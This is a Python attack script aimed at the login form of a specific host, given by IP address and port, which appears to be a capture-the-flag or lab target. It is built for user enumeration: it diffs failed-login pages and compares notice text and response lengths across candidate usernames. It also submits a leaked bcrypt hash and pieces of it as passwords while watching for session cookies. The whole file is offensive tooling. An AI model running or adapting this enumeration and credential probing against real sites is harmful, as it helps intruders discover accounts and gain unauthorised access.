# -*- coding: utf-8 -*-
"""Diff login failure page vs baseline to read the exact notice; user enumeration."""
import re, difflib, time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"


def req(method, path, tries=3, **kw):
    last = None
    for i in range(tries):
        try:
            kw.setdefault("timeout", 25)
            kw.setdefault("allow_redirects", False)
            h = dict(UA)
            h.update(kw.pop("headers", {}) or {})
            return requests.request(method, BASE + path, headers=h, **kw)
        except Exception as e:
            last = e
            time.sleep(0.8 * (i + 1))
    raise last


base = req("GET", "/login").text
r = req("POST", "/login", data={"user_login": USER, "user_pass": "zzz"}).text
print("GET len", len(base), "POST len", len(r))
sm = difflib.SequenceMatcher(None, base, r, autojunk=False)
for tag, i1, i2, j1, j2 in sm.get_opcodes():
    if tag != "equal":
        print("%-8s base[%d:%d]=%r  post[%d:%d]=%r" % (tag, i1, i2, base[i1:i2][:300], j1, j2, r[j1:j2][:300]))

print()
print("=== user enumeration: unknown user vs known user")
for u in ["nosuchuser_zzz", USER, "admin", "editor", ""]:
    rr = req("POST", "/login", data={"user_login": u, "user_pass": "zzz"})
    note = re.search(r'<p class="notice[^"]*">(.*?)</p>', rr.text, re.S)
    print("%-16s len=%-6d notice=%r" % (u or "(empty)", len(rr.text),
                                        " ".join(note.group(1).split())[:90] if note else None))

print()
print("=== notice element on failed login (search all p tags)")
for m in re.finditer(r"<p\b[^>]*>(.*?)</p>", r, re.S):
    txt = " ".join(re.sub(r"<[^>]+>", "", m.group(1)).split())
    if txt:
        print("P:", txt[:150])

print()
print("=== password = hash string / other")
for p in [HASH, HASH[7:], "$2y$10$", "7fPgbkMZgT04ncGAPfYxUu"]:
    rr = req("POST", "/login", data={"user_login": USER, "user_pass": p})
    print("%-30s len=%-6d cookie=%s" % (p[:30], len(rr.text), rr.headers.get("Set-Cookie")))
